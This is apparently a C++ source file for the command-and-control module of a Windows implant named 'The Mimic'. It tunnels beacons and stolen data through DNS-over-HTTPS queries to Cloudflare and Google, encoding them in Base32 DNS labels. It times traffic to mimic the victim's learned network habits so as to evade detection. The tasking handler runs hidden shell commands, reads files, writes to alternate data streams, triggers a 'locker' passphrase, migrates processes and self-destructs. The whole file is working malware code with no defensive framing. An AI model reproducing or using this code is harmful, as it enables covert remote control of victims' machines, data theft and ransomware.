/*
 * The Mimic — C2 Traffic Shaper (C++ native)
 * DNS-over-HTTPS via WinHTTP. Beacon timing shaped to match
 * learned user network profile. Base32 encoding in DNS labels.
 */

#include "mimic.h"
#include <random>
#include <sstream>
#include <iomanip>
#include <queue>

namespace C2 {

static std::string g_domain;
static std::string g_session_id;
static uint32_t    g_seq = 0;
static const BehaviorProfile* g_prof = nullptr;

struct ExfilItem {
    int priority;
    double timestamp;
    std::vector<uint8_t> data;
    bool operator>(const ExfilItem& o) const {
        return priority > o.priority || (priority == o.priority && timestamp > o.timestamp);
    }
};
static std::priority_queue<ExfilItem, std::vector<ExfilItem>, std::greater<ExfilItem>> g_exfil_queue;
static std::mutex g_exfil_lock;

// ---- Base32 ----

static const char B32[] = "abcdefghijklmnopqrstuvwxyz234567";

static std::string Base32Encode(const uint8_t* data, size_t len) {
    std::string out;
    int bits = 0, val = 0;
    for (size_t i = 0; i < len; i++) {
        val = (val << 8) | data[i];
        bits += 8;
        while (bits >= 5) {
            bits -= 5;
            out += B32[(val >> bits) & 0x1F];
        }
    }
    if (bits > 0) out += B32[(val << (5 - bits)) & 0x1F];
    return out;
}

static std::vector<uint8_t> Base32Decode(const std::string& s) {
    std::vector<uint8_t> out;
    int bits = 0, val = 0;
    for (char c : s) {
        c = (char)tolower(c);
        int idx = -1;
        if (c >= 'a' && c <= 'z') idx = c - 'a';
        else if (c >= '2' && c <= '7') idx = c - '2' + 26;
        if (idx < 0) continue;
        val = (val << 5) | idx;
        bits += 5;
        if (bits >= 8) {
            bits -= 8;
            out.push_back((uint8_t)((val >> bits) & 0xFF));
        }
    }
    return out;
}

// ---- Session ID ----

static std::string GenerateSessionId() {
    LARGE_INTEGER ts;
    QueryPerformanceCounter(&ts);
    uint8_t buf[12];
    memcpy(buf, &ts.QuadPart, 8);
    // Mix with tick count
    DWORD tc = GetTickCount();
    memcpy(buf + 8, &tc, 4);

    // MD5-like hash to 8 chars
    BCRYPT_ALG_HANDLE alg;
    BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
    uint8_t hash[32];
    ULONG hlen = 0;
    BCryptHash(alg, NULL, 0, buf, sizeof(buf), hash, 32);
    BCryptCloseAlgorithmProvider(alg, 0);

    char id[9];
    for (int i = 0; i < 4; i++)
        sprintf_s(id + i * 2, 3, "%02x", hash[i]);
    return std::string(id, 8);
}

// ---- DNS Wire Format ----

static std::vector<uint8_t> BuildDNSQuery(const std::string& qname, uint16_t qtype = 16) {
    std::vector<uint8_t> pkt;
    // Transaction ID
    uint16_t txid = (uint16_t)(GetTickCount() & 0xFFFF);
    pkt.push_back(txid >> 8); pkt.push_back(txid & 0xFF);
    // Flags: standard query, RD
    pkt.push_back(0x01); pkt.push_back(0x00);
    // QDCount=1, AN=0, NS=0, AR=0
    pkt.push_back(0x00); pkt.push_back(0x01);
    pkt.push_back(0x00); pkt.push_back(0x00);
    pkt.push_back(0x00); pkt.push_back(0x00);
    pkt.push_back(0x00); pkt.push_back(0x00);

    // QNAME
    std::istringstream iss(qname);
    std::string label;
    while (std::getline(iss, label, '.')) {
        pkt.push_back((uint8_t)label.size());
        for (char c : label) pkt.push_back(c);
    }
    pkt.push_back(0);  // Root

    // QTYPE (TXT=16), QCLASS (IN=1)
    pkt.push_back(qtype >> 8); pkt.push_back(qtype & 0xFF);
    pkt.push_back(0x00); pkt.push_back(0x01);

    return pkt;
}

static std::vector<uint8_t> ExtractTXT(const uint8_t* data, size_t len) {
    if (len < 12) return {};
    size_t off = 12;

    // Skip question
    while (off < len) {
        if (data[off] == 0) { off += 5; break; }
        else if ((data[off] & 0xC0) == 0xC0) { off += 6; break; }
        else off += 1 + data[off];
    }

    // Parse answers for TXT
    while (off + 12 <= len) {
        // Skip NAME
        if ((data[off] & 0xC0) == 0xC0) off += 2;
        else { while (off < len && data[off]) off += 1 + data[off]; off++; }

        if (off + 10 > len) break;
        uint16_t rtype = (data[off] << 8) | data[off + 1];
        uint16_t rdlen = (data[off + 8] << 8) | data[off + 9];
        off += 10;

        if (rtype == 16 && off + 1 < len) {
            uint8_t txt_len = data[off];
            if (off + 1 + txt_len <= len)
                return std::vector<uint8_t>(data + off + 1, data + off + 1 + txt_len);
        }
        off += rdlen;
    }
    return {};
}

// ---- WinHTTP DoH ----

static std::vector<uint8_t> DoHQuery(const std::vector<uint8_t>& dns_query) {
    std::vector<uint8_t> result;

    // Rotate endpoints
    static int ep_idx = 0;
    const wchar_t* hosts[] = { L"cloudflare-dns.com", L"dns.google" };
    const wchar_t* host = hosts[ep_idx++ % 2];

    HINTERNET session = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return result;

    HINTERNET conn = WinHttpConnect(session, host, INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!conn) { WinHttpCloseHandle(session); return result; }

    HINTERNET req = WinHttpOpenRequest(conn, L"POST", L"/dns-query",
                                        NULL, WINHTTP_NO_REFERER,
                                        WINHTTP_DEFAULT_ACCEPT_TYPES,
                                        WINHTTP_FLAG_SECURE);
    if (!req) { WinHttpCloseHandle(conn); WinHttpCloseHandle(session); return result; }

    // Headers
    WinHttpAddRequestHeaders(req,
        L"Content-Type: application/dns-message\r\nAccept: application/dns-message",
        -1, WINHTTP_ADDREQ_FLAG_ADD);

    // Send
    if (!WinHttpSendRequest(req, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                             (LPVOID)dns_query.data(), (DWORD)dns_query.size(),
                             (DWORD)dns_query.size(), 0)) {
        WinHttpCloseHandle(req); WinHttpCloseHandle(conn); WinHttpCloseHandle(session);
        return result;
    }

    if (!WinHttpReceiveResponse(req, NULL)) {
        WinHttpCloseHandle(req); WinHttpCloseHandle(conn); WinHttpCloseHandle(session);
        return result;
    }

    // Read response
    DWORD bytesAvail = 0;
    while (WinHttpQueryDataAvailable(req, &bytesAvail) && bytesAvail > 0) {
        std::vector<uint8_t> buf(bytesAvail);
        DWORD bytesRead = 0;
        WinHttpReadData(req, buf.data(), bytesAvail, &bytesRead);
        result.insert(result.end(), buf.begin(), buf.begin() + bytesRead);
    }

    WinHttpCloseHandle(req);
    WinHttpCloseHandle(conn);
    WinHttpCloseHandle(session);

    return result;
}

// ---- Init ----

void Init(const std::string& domain) {
    g_domain = domain;
    g_session_id = GenerateSessionId();
    g_seq = 0;
    Syscall::Init();
}

void SetProfile(const BehaviorProfile* prof) {
    g_prof = prof;
}

// ---- Beacon ----

std::vector<uint8_t> Beacon(const std::vector<uint8_t>& data) {
    if (data.empty()) {
        // Heartbeat
        std::string qname = "hb." + g_session_id + "." + g_domain;
        auto query = BuildDNSQuery(qname);
        auto resp = DoHQuery(query);
        return ExtractTXT(resp.data(), resp.size());
    }

    // Data beacon — encode into DNS labels
    std::string encoded = Base32Encode(data.data(), data.size());

    // Split into 50-char chunks
    std::vector<std::string> chunks;
    for (size_t i = 0; i < encoded.size(); i += 50)
        chunks.push_back(encoded.substr(i, 50));

    std::vector<uint8_t> last_response;
    for (size_t ci = 0; ci < chunks.size(); ci++) {
        // Split chunk into DNS labels (max 12 chars each)
        std::string subdomain;
        for (size_t j = 0; j < chunks[ci].size(); j += 12) {
            if (!subdomain.empty()) subdomain += ".";
            subdomain += chunks[ci].substr(j, 12);
        }

        char seq_hex[8], chunk_hex[4];
        sprintf_s(seq_hex, "%04x", g_seq);
        sprintf_s(chunk_hex, "%02x", (int)ci);

        std::string qname = g_session_id + "." + seq_hex + "." +
                             chunk_hex + "." + subdomain + "." + g_domain;
        auto query = BuildDNSQuery(qname);
        auto resp = DoHQuery(query);
        last_response = ExtractTXT(resp.data(), resp.size());
    }
    g_seq++;
    return last_response;
}

// ---- Traffic Shaping ----

double GetBeaconDelay(const BehaviorProfile* prof) {
    if (!prof) return 300.0;

    SYSTEMTIME st;
    GetLocalTime(&st);
    int hour = st.wHour;

    double mean = prof->net_profile[hour].mean;
    if (mean < 2.0) return 600.0;  // Quiet hour — long delay

    double target_per_hour = mean * 0.05;
    if (target_per_hour < 1.0) target_per_hour = 1.0;

    double base = 3600.0 / target_per_hour;

    // Jitter 0.8-1.2
    static std::mt19937 rng(GetTickCount());
    std::uniform_real_distribution<double> jitter(0.8, 1.2);
    return base * jitter(rng);
}

bool ShouldSendNow(const BehaviorProfile* prof) {
    if (!prof) return false;
    SYSTEMTIME st;
    GetLocalTime(&st);
    return prof->net_profile[st.wHour].mean >= 2.0;
}

// ---- Tasking ----

std::vector<uint8_t> ExecuteTasking(const std::vector<uint8_t>& raw) {
    if (raw.empty()) return {};

    uint8_t opcode = raw[0];
    std::vector<uint8_t> payload(raw.begin() + 1, raw.end());
    std::string payload_str(payload.begin(), payload.end());

    switch (opcode) {
    case 0x01: return {};  // ACK

    case 0x02: {
        // Shell command
        STARTUPINFOW si = { sizeof(si) };
        PROCESS_INFORMATION pi = {};
        si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
        si.wShowWindow = SW_HIDE;

        HANDLE rd, wr;
        SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
        CreatePipe(&rd, &wr, &sa, 0);
        SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
        si.hStdOutput = wr; si.hStdError = wr;

        std::wstring wcmd(payload_str.begin(), payload_str.end());
        std::wstring cmdline = L"cmd.exe /c " + wcmd;
        std::vector<wchar_t> buf(cmdline.begin(), cmdline.end());
        buf.push_back(0);

        if (CreateProcessW(NULL, buf.data(), NULL, NULL, TRUE,
                           CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            CloseHandle(wr);
            std::vector<uint8_t> output;
            char rbuf[4096]; DWORD br;
            while (ReadFile(rd, rbuf, sizeof(rbuf), &br, NULL) && br)
                output.insert(output.end(), rbuf, rbuf + br);
            CloseHandle(rd);
            WaitForSingleObject(pi.hProcess, 30000);
            CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
            return output;
        }
        CloseHandle(rd); CloseHandle(wr);
        return { 'E','R','R' };
    }

    case 0x03: {
        // Read file
        HANDLE hf = CreateFileA(payload_str.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                 NULL, OPEN_EXISTING, 0, NULL);
        if (hf == INVALID_HANDLE_VALUE) return { 'E','R','R' };
        std::vector<uint8_t> data(65536);
        DWORD br;
        ReadFile(hf, data.data(), (DWORD)data.size(), &br, NULL);
        CloseHandle(hf);
        data.resize(br);
        return data;
    }

    case 0x04: {
        // Write to ADS: 2-byte path_len + path + data
        if (payload.size() < 2) return { 'E','R','R' };
        uint16_t path_len = *(uint16_t*)payload.data();
        if (payload.size() < 2u + path_len) return { 'E','R','R' };
        std::string ads_path(payload.begin() + 2, payload.begin() + 2 + path_len);
        HANDLE hf = CreateFileA(ads_path.c_str(), GENERIC_WRITE, 0,
                                 NULL, CREATE_ALWAYS, 0, NULL);
        if (hf == INVALID_HANDLE_VALUE) return { 'E','R','R' };
        DWORD bw;
        WriteFile(hf, payload.data() + 2 + path_len,
                  (DWORD)(payload.size() - 2 - path_len), &bw, NULL);
        CloseHandle(hf);
        return { 'O','K' };
    }

    case 0x05: {
        // Beacon interval update OR locker activation
        try {
            double val = std::stod(payload_str);
            // It's a number — update interval (handled by caller)
            std::string r = "interval:" + std::to_string(val);
            return std::vector<uint8_t>(r.begin(), r.end());
        } catch (...) {
            // Not a number — locker activation passphrase
            std::vector<uint8_t> r = { 'L','O','C','K','E','R',':' };
            r.insert(r.end(), payload.begin(), payload.end());
            return r;
        }
    }

    case 0x06: {
        // Force migrate to PID
        if (payload.size() < 4) return { 'E','R','R' };
        DWORD pid = *(DWORD*)payload.data();
        std::string r = "MIGRATE:" + std::to_string(pid);
        return std::vector<uint8_t>(r.begin(), r.end());
    }

    case 0x10:
        // Self-destruct (caller handles)
        return { 'A','C','K' };
    }

    return {};
}

// ---- Exfil Queue ----

void QueueExfil(const std::vector<uint8_t>& data, int priority) {
    std::lock_guard<std::mutex> lk(g_exfil_lock);
    g_exfil_queue.push({ priority, (double)time(NULL), data });
}

int FlushExfil(int max_chunks) {
    if (!ShouldSendNow(g_prof)) return 0;

    std::lock_guard<std::mutex> lk(g_exfil_lock);
    int sent = 0;
    while (sent < max_chunks && !g_exfil_queue.empty()) {
        auto item = g_exfil_queue.top();
        g_exfil_queue.pop();
        Beacon(item.data);
        sent++;
        // Burst timing: 50-200ms between
        Sleep(50 + (GetTickCount() % 150));
    }
    return sent;
}

} // namespace C2
